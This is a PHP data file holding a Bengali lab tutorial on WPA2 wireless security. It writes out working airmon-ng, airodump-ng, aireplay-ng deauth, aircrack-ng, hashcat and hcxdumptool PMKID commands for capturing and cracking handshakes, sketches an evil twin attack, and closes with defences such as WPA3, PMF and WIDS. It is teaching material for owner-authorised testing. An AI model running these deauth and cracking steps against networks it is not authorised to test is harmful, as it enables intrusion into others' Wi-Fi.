<?php
return [
    'title'   => 'Cyber Security Lab 15: Wireless Security – WPA2 Handshake Capture, Crack, Evil Twin ও WPA3',
    'cat'     => 'security',
    'date'    => '2026-11-13',
    'level'   => 'Intermediate to advanced',
    'time'    => '60 min lab',
    'image'   => '/images/blog/sec-lab-15-wireless-security-wpa2.svg',
    'summary' => 'নিজের test AP-তে monitor mode, airodump দিয়ে network scan, deauth + 4-way handshake capture, aircrack/hashcat দিয়ে passphrase test, PMKID attack, evil twin ও rogue AP-র ধারণা এবং WPA2 vs WPA3, enterprise ও defence। শুধু নিজের AP-তে।',
    'lab'     => <<<'LAB'
@overview
Wi-Fi-র নিরাপত্তা passphrase-এর শক্তির উপর নির্ভর। WPA2-PSK-এর দুর্বলতা: handshake capture করে **offline** passphrase guess করা যায়। এই lab-এ **নিজের test AP**-তে এটা করে দেখব এবং কীভাবে ঠেকানো যায় শিখব।

> warn: শুধু **নিজের Wi-Fi/test AP**-তে। অন্যের Wi-Fi-তে deauth/capture/crack বাংলাদেশসহ সর্বত্র অপরাধ। এমনকি শুধু অন্যের network scan-ও অনেক দেশে বেআইনি।

WPA ধরন | নিরাপত্তা
WEP | ভাঙা, কয়েক মিনিটে crack
WPA2-PSK | handshake capture + offline crack সম্ভব (দুর্বল pw)
WPA3-SAE | offline guessing প্রতিরোধী (Dragonfly)
WPA2/3-Enterprise | প্রতি user RADIUS login, PSK নেই

@scenario
আপনার কাছে একটা test router (বা phone hotspot) আছে, WPA2-PSK, এবং monitor-mode-সক্ষম Wi-Fi adapter। লক্ষ্য: নিজের AP-র handshake capture করে দেখা passphrase শক্ত নাকি দুর্বল, এবং defence।

@objectives
- Monitor mode
- airodump network scan
- Target channel ও BSSID
- Deauth + handshake capture
- aircrack/hashcat দিয়ে crack
- PMKID attack
- Evil twin/rogue AP ধারণা
- WPA2 vs WPA3 ও defence

@requirements
- নিজের test AP (WPA2-PSK, পরিচিত password)
- Monitor-mode Wi-Fi adapter (USB, যেমন Atheros/Ralink) – অনেক built-in card monitor/injection করে না
- Kali (aircrack-ng suite)

@topology
Kali (monitor) ← handshake ← your AP ← your phone (reconnect)। (উপরের diagram)

@table
Step | tool | ফল
Monitor mode | airmon-ng | wlan0mon
Scan | airodump-ng | AP, client, channel
Capture | airodump + aireplay | .cap handshake
Crack | aircrack-ng / hashcat | passphrase (yes/no)
PMKID | hcxdumptool | clientless hash

@step Monitor mode
#purpose
Normal mode শুধু নিজের traffic দেখে; monitor mode আশেপাশের সব frame।
#config
[[term title="Monitor mode"]]
$ sudo airmon-ng check kill          # conflicting process বন্ধ
$ sudo airmon-ng start wlan0
$ iwconfig                           # wlan0mon in monitor mode
[[/term]]
#explain
`airmon-ng check kill` NetworkManager ইত্যাদি বন্ধ করে (নাহলে capture ব্যাহত)। সব adapter monitor/injection করে না – capture-এর জন্য নির্দিষ্ট chipset লাগে।
#expected
wlan0mon monitor mode-এ।

@step Network scan ও target
#purpose
নিজের AP-র BSSID ও channel।
#config
[[term title="Scan"]]
$ sudo airodump-ng wlan0mon
 BSSID              CH  ENC   ESSID
 AA:BB:CC:11:22:33  6   WPA2  MyTestAP
# target lock:
$ sudo airodump-ng -c 6 --bssid AA:BB:CC:11:22:33 -w capture wlan0mon
[[/term]]
#explain
নিজের AP-র BSSID ও channel নিশ্চিত করুন – অন্য কারও AP-তে কখনো নয়। `-w` দিয়ে capture file।
#expected
নিজের AP channel 6-এ lock।

@step Handshake capture
#purpose
4-way handshake (client reconnect-এর সময়) ধরা।
#config
[[term title="Capture the handshake"]]
# এক terminal-এ airodump চলছে; আরেক terminal-এ deauth (নিজের client):
$ sudo aireplay-ng --deauth 5 -a AA:BB:CC:11:22:33 -c <your-client-mac> wlan0mon
# airodump-এর উপরে "WPA handshake: AA:BB:CC:11:22:33" দেখা যাবে
[[/term]]
#explain
Deauth packet client-কে disconnect করায়; সে আবার connect করার সময় 4-way handshake পাঠায়, যা capture হয়। **নিজের client-কেই deauth করুন।** Handshake-এ password থাকে না, কিন্তু password যাচাইয়ের জন্য যথেষ্ট তথ্য থাকে।
#expected
"WPA handshake" capture।

@step Crack / passphrase test
#purpose
Captured handshake-এর বিরুদ্ধে passphrase guess।
#config
[[term title="aircrack and hashcat"]]
$ sudo aircrack-ng -w /usr/share/wordlists/rockyou.txt capture-01.cap
# অথবা hashcat (দ্রুত):
$ hcxpcapngtool -o hash.hc22000 capture-01.cap
$ hashcat -m 22000 hash.hc22000 /usr/share/wordlists/rockyou.txt
[[/term]]
#explain
Crack **শুধু তখনই সফল যখন passphrase wordlist-এ আছে** (দুর্বল)। শক্ত random passphrase wordlist/mask-এ পাওয়া যায় না – এটাই মূল শিক্ষা: লম্বা random Wi-Fi password দিন।
#expected
দুর্বল password crack হয়; শক্ত হয় না।

@step PMKID ও evil twin (ধারণা)
#purpose
Handshake ছাড়া attack ও rogue AP।
#config
[[term title="PMKID (clientless)"]]
$ sudo hcxdumptool -i wlan0mon --enable_status=1 -o pmkid.pcapng
$ hcxpcapngtool -o pmkid.hc22000 pmkid.pcapng
$ hashcat -m 22000 pmkid.hc22000 rockyou.txt
[[/term]]
**Evil twin** (ধারণা): একই নামের নকল AP (airgeddon/hostapd) বানিয়ে victim-কে সংযোগে প্রলুব্ধ করে credential captive portal-এ নেওয়া। **শুধু নিজের/অনুমোদিত awareness test-এ** – অন্যথায় গুরুতর অপরাধ।
#explain
PMKID কিছু router-এ client reconnect ছাড়াই (clientless) hash দেয়। Evil twin social engineering + wireless – corporate Wi-Fi-র বড় ঝুঁকি।
#expected
PMKID hash (router সমর্থন করলে)।

@step WPA3, Enterprise ও defence
#purpose
কীভাবে ঠেকানো যায়।
#config
ব্যবস্থা | কেন
দীর্ঘ random passphrase (15+) | offline crack অসম্ভব
WPA3-SAE | handshake থাকলেও offline guessing প্রতিরোধী
WPA2/3-Enterprise (802.1X) | PSK নেই, প্রতি user RADIUS, revoke সহজ
Guest network আলাদা | corporate থেকে বিচ্ছিন্ন
PMF (802.11w) | deauth attack আটকায়
WIDS | rogue/evil twin detect
#explain
Home-এ: শক্ত password + WPA3 (সম্ভব হলে)। Corporate-এ: WPA2/3-Enterprise + PMF + WIDS। PMF (Protected Management Frames) deauth-ভিত্তিক capture কঠিন করে।
#expected
Defence তালিকা।

@verify
[[term title="Verify"]]
$ aircrack-ng capture-01.cap          # "1 handshake" দেখায়
$ sudo airmon-ng stop wlan0mon ; sudo systemctl start NetworkManager
[[/term]]
- নিজের AP-র handshake capture হয়েছে।
- দুর্বল password crack, শক্ত password নয়।
- WPA2 vs WPA3 ও defence বোঝা।

@trouble
Problem | Cause | Fix
Monitor mode নেই | adapter সমর্থন করে না | compatible USB adapter
Handshake আসে না | client নেই/দূরে | deauth, client কাছে
aircrack "no networks found" | cap-এ handshake নেই | আবার capture
hashcat slow | CPU/VM | GPU, ছোট wordlist
অন্যের AP দেখা যাচ্ছে | স্বাভাবিক, কিন্তু | কখনো attack করবেন না

@summary
নিজের test AP-তে monitor mode, airodump scan, deauth দিয়ে 4-way handshake capture, aircrack/hashcat দিয়ে passphrase test, PMKID ও evil twin-এর ধারণা নিলাম এবং WPA2 vs WPA3, enterprise ও defence শিখলাম – শুধু নিজের AP-তে।

@outcomes
- Monitor mode ও wireless capture বুঝবেন
- WPA2-PSK-এর দুর্বলতা ব্যাখ্যা করতে পারবেন
- Handshake/PMKID attack ও সীমা বুঝবেন
- শক্তিশালী wireless defence সুপারিশ করবেন

@practice
1. নিজের AP-তে একবার দুর্বল, একবার শক্ত password দিয়ে crack-এর পার্থক্য দেখুন।
2. WPA3 চালু করে handshake capture চেষ্টা করুন।
3. PMF (802.11w) on করে deauth-এর প্রভাব দেখুন।

@seo
description: Cyber Security Lab 15 বাংলায়: wireless security WPA2 handshake capture, monitor mode airodump, deauth, aircrack hashcat, PMKID, evil twin ও WPA3 defence – শুধু নিজের AP-তে ethical।
keywords: wifi hacking bangla, wpa2 handshake, aircrack-ng, monitor mode, PMKID attack, evil twin, WPA3, wireless security
LAB,
];
